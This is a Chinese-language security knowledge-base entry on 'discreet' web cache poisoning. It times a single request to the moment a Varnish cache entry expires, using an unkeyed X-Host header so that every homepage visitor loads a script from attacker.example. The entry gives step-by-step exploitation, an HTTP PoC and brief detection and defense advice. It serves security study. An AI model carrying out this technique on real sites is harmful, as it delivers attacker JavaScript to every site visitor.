---
id: web-generic-cache-poisoning-age-max-age-expiry-window-discreet-first-request-poison
title: 按 Age 与 max-age 计算缓存过期窗口做“谨慎投毒”：在缓存条目过期瞬间成为首个带毒请求写入者，避免高流量轰炸与对全站访客的持续误伤
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: cache-poisoning-age-max-age-expiry-window-discreet-poison
tags:
- web
- cache-poisoning
- timing
- age
- max-age
- varnish
- x-host
- unkeyed-header
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:01:43+08:00'
  notes: '已对照原文核对：Via: 1.1 varnish-v4、Age: 174 与 Cache-Control: public, max-age=1800 的剩余 TTL 计算、X-Host→script src、在缓存过期瞬间成为首个写入者的谨慎投毒及高频重放不可用的讨论均与原文一致；目标域占位。未实测。'
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-age-max-age-expiry-window-discreet-first-request-poison/
draft: false
kb_aliases:
- 谨慎投毒
- discreet cache poisoning
- Age max-age 过期窗口
- 缓存过期瞬间投毒
- 首个请求写入缓存
- X-Host 投毒 script src
---

## 一句话结论

要把缓存投毒打到真实主页而又不长时间毒害所有访客，可以用响应里的 `Age`（当前条目已存在多久）和 `Cache-Control: max-age`（能存活多久）算出剩余 TTL：在缓存条目刚过期的瞬间发出唯一一个带毒请求，成为过期后的第一个写入者，于是后续访问者的主页都被导向攻击者；相比 Burp Intruder 或脚本持续狂发，这种方式对站点和访客的误伤最小。

## 原理

- **缓存条目的生命周期**：CDN/反代（如 Varnish）缓存一个响应 `max-age` 秒；每命中一次，响应带 `Age` 表示该副本已缓存了多久。缓存过期前的所有请求都返回旧副本；**过期后的第一个请求**会回源取新响应并（重新）写入缓存。
- **窗口计算**：当 `Age: 174`、`Cache-Control: public, max-age=1800` 时，该条目大约还剩 `1800 - 174` 秒（以缓存节点时钟为准，需留余量）。在这个窗口结束的瞬间发带恶意未键头的请求，即可让带毒响应成为新的缓存内容。
- **为什么不狂发**：用 Burp Intruder 或自定义脚本高频重放会：① 流量大、几乎不可用；② 在非过期窗口内请求只会命中旧缓存（若旧缓存是正常的），或在过期后立刻持续毒化，误伤范围不可控。按过期窗口精确发送只需一两个请求。
- **为什么可行**：很多站点直接用第三方缓存（Varnish 等）并暴露 `Age`/`max-age`；即使不知道确切过期时间，也可从响应头推算，或逆向缓存到期机制（读文档、监控站点）。
- **payload**：未键头（如 `X-Host`）被用于生成 `<script src="https://<X-Host>/sites/files/foo.js">`，把 X-Host 指向攻击者服务器即可让主页加载攻击者 JS。

## 触发条件

- 存在未键输入可改变主页响应（如 `X-Host` 控制脚本地址）。
- 响应暴露 `Age` 与 `Cache-Control: max-age`（或其它可推算的 TTL 线索），缓存过期后可被首个请求写入。
- 攻击者服务器能提供对应路径的恶意 JS。

## 利用步骤

1. 找到未键输入：`GET /` 带 `X-Host: attacker.example` → 响应出现 `<script src="https://attacker.example/sites/files/foo.js"></script>`（先带 cache buster 验证）。
2. 记录缓存元数据：`Via: 1.1 varnish-v4`、`Age: <当前年龄>`、`Cache-Control: public, max-age=<TTL>`。
3. 计算剩余时间 `max-age - Age`（可反复读取 Age 校准、或按最大/最小估计设闹钟）。
4. 在预计过期时刻（略提前一点）发送一个带 `X-Host: attacker.example` 的无 buster `GET /` 请求；若命中/未命中可在响应 `Age` 看到新值（接近 0）。
5. 之后 1800 秒内所有访问主页的用户都会加载攻击者脚本；可等到下次过期再重复。

## PoC

```http
# 投毒请求（对真实主页、不带 buster，在缓存过期瞬间发出）
GET / HTTP/1.1
Host: www.target.example
X-Host: attacker.example

# 响应（正常情况下的观测）：
# Via: 1.1 varnish-v4
# Age: 174
# Cache-Control: public, max-age=1800
# ...
# <script src="https://attacker.example/sites/files/foo.js"></script>
```

```text
剩余 TTL ≈ max-age(1800) - Age(174) = 1626 秒
# 在过期瞬间发唯一一个带毒请求 → 它成为新缓存条目
```

## 变体与关联

- 前置方法论与 cache buster：[[web-generic-cache-poisoning-methodology-param-miner-unkeyed-input-cache-buster-inject-verify]]。
- 基础验证：[[web-generic-cache-poisoning-xfh-og-image-meta-attribute-breakout-xss]]。
- 持续重放（TTL 很短/无法精确计时）也是常见替代；若 TTL 很长，一次成功即可长期生效。
- 相关：[[web-generic-cache-poisoning-targeted-ua-cache-key-harvest]]（Vary UA 下的定向投毒）、[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]。
- 变体：TTL 还可以从 `Expires`、CDN 文档、响应头刷新（`Age` 变小说明被重新写入）来推断。

## 检测与防御

- 缓存层把未键头纳入键或剥离；对动态主页缩短 `max-age` 或改用 `Vary`。
- 检测：对同一 URL 的请求有两个不同 `Age` 重置（尤其伴随异常自定义头）的点；缓存条目变为包含外部域名脚本。
- 防御：不要在页面中引用由请求头生成的绝对 URL；对缓存对象做完整性监控与快速清除（purge）能力。
